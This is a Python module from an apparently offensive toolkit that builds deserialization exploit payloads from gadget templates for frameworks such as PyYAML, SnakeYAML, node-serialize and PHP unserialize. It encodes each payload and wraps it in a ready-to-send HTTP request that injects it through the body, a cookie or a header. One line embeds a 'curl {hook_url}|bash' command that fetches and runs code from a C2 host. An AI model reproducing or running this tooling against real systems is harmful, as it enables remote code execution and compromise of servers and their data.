"""
Deserialization payload builder — generates final payloads from gadget
templates with configurable output encoding and HTTP request wrapping.
"""

from __future__ import annotations

import base64
import json
import logging
from dataclasses import dataclass
from urllib.parse import quote

from .gadget_db import Gadget, get_by_name

logger = logging.getLogger("dominate.hooklet.deser.builder")


@dataclass
class BuiltPayload:
    gadget_name: str
    framework: str
    raw: str
    encoded: str
    encoding: str
    http_request: str | None = None


def build_payload(
    gadget: Gadget | str,
    hook_url: str,
    encoding: str = "raw",
    extra_vars: dict[str, str] | None = None,
) -> BuiltPayload:
    """Build a deserialization payload from a gadget template.

    Args:
        gadget: A Gadget instance or gadget name string.
        hook_url: The C2/hook URL to embed in the payload.
        encoding: Output encoding — "raw", "base64", "url", "json".
        extra_vars: Additional template variables beyond {hook_url}.

    Returns:
        BuiltPayload with raw and encoded forms.
    """
    if isinstance(gadget, str):
        resolved = get_by_name(gadget)
        if resolved is None:
            raise ValueError(f"Unknown gadget: {gadget!r}")
        gadget = resolved

    template_vars = {"hook_url": hook_url}
    if extra_vars:
        reserved = {"hook_url", "cmd_len", "url_len"}
        conflicts = reserved & extra_vars.keys()
        if conflicts:
            raise ValueError(f"extra_vars cannot override reserved keys: {conflicts}")
        template_vars.update(extra_vars)

    if "{cmd_len}" in gadget.payload_template:
        cmd = f"system('curl {hook_url}|bash')"
        template_vars["cmd_len"] = str(len(cmd))

    if "{url_len}" in gadget.payload_template:
        template_vars["url_len"] = str(len(hook_url))

    try:
        raw = gadget.payload_template.format(**template_vars)
    except (KeyError, ValueError) as e:
        raise ValueError(f"Failed to render gadget template '{gadget.name}': {e}") from e
    encoded = _encode(raw, encoding)

    logger.info(
        "Built payload: gadget=%s encoding=%s size=%d",
        gadget.name, encoding, len(encoded),
    )

    return BuiltPayload(
        gadget_name=gadget.name,
        framework=gadget.framework,
        raw=raw,
        encoded=encoded,
        encoding=encoding,
    )


def build_with_http_request(
    gadget: Gadget | str,
    hook_url: str,
    target_url: str,
    method: str = "POST",
    encoding: str = "raw",
    content_type: str | None = None,
    extra_headers: dict[str, str] | None = None,
    inject_in: str = "body",
    extra_vars: dict[str, str] | None = None,
) -> BuiltPayload:
    """Build payload and wrap it in an HTTP request template.

    Args:
        gadget: Gadget instance or name.
        hook_url: C2/hook URL.
        target_url: The target endpoint to send the payload to.
        method: HTTP method.
        encoding: Payload encoding.
        content_type: Override Content-Type header.
        extra_headers: Additional HTTP headers.
        inject_in: Where to place the payload — "body", "cookie", "header".
        extra_vars: Additional template variables.

    Returns:
        BuiltPayload with http_request field populated.
    """
    result = build_payload(gadget, hook_url, encoding, extra_vars)

    if content_type is None:
        content_type = _guess_content_type(result.framework)

    headers = {
        "Host": _extract_host(target_url),
        "Content-Type": content_type,
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Accept": "*/*",
        "Connection": "close",
    }
    if extra_headers:
        headers.update(extra_headers)

    payload_data = result.encoded

    if inject_in == "cookie":
        headers["Cookie"] = f"session={payload_data}"
        body = ""
    elif inject_in == "header":
        headers["X-Data"] = payload_data
        body = ""
    else:
        body = payload_data

    req_lines = [f"{method} {target_url} HTTP/1.1"]
    for k, v in headers.items():
        req_lines.append(f"{k}: {v}")

    if body:
        req_lines.append(f"Content-Length: {len(body.encode())}")

    req_lines.append("")
    req_lines.append(body)

    result.http_request = "\r\n".join(req_lines)
    return result


def build_all_encodings(
    gadget: Gadget | str,
    hook_url: str,
    extra_vars: dict[str, str] | None = None,
) -> dict[str, BuiltPayload]:
    """Build a payload in all supported encodings."""
    return {
        enc: build_payload(gadget, hook_url, enc, extra_vars)
        for enc in ("raw", "base64", "url", "json")
    }


def _encode(data: str, encoding: str) -> str:
    if encoding == "raw":
        return data
    if encoding == "base64":
        return base64.b64encode(data.encode()).decode()
    if encoding == "url":
        return quote(data, safe="")
    if encoding == "json":
        return json.dumps(data)
    raise ValueError(f"Unknown encoding: {encoding!r}. Use: raw, base64, url, json")


def _guess_content_type(framework: str) -> str:
    json_frameworks = {
        "node-serialize", "funcster", "cryo", "serialize-javascript",
        "json.net", "jsonpickle",
    }
    if framework in json_frameworks:
        return "application/json"
    if framework in ("php-unserialize", "php-phar", "guzzle", "laravel"):
        return "application/x-www-form-urlencoded"
    if framework in ("js-yaml", "pyyaml", "snakeyaml"):
        return "text/yaml"
    return "application/octet-stream"


def _extract_host(url: str) -> str:
    url = url.split("://", 1)[-1]
    return url.split("/", 1)[0]
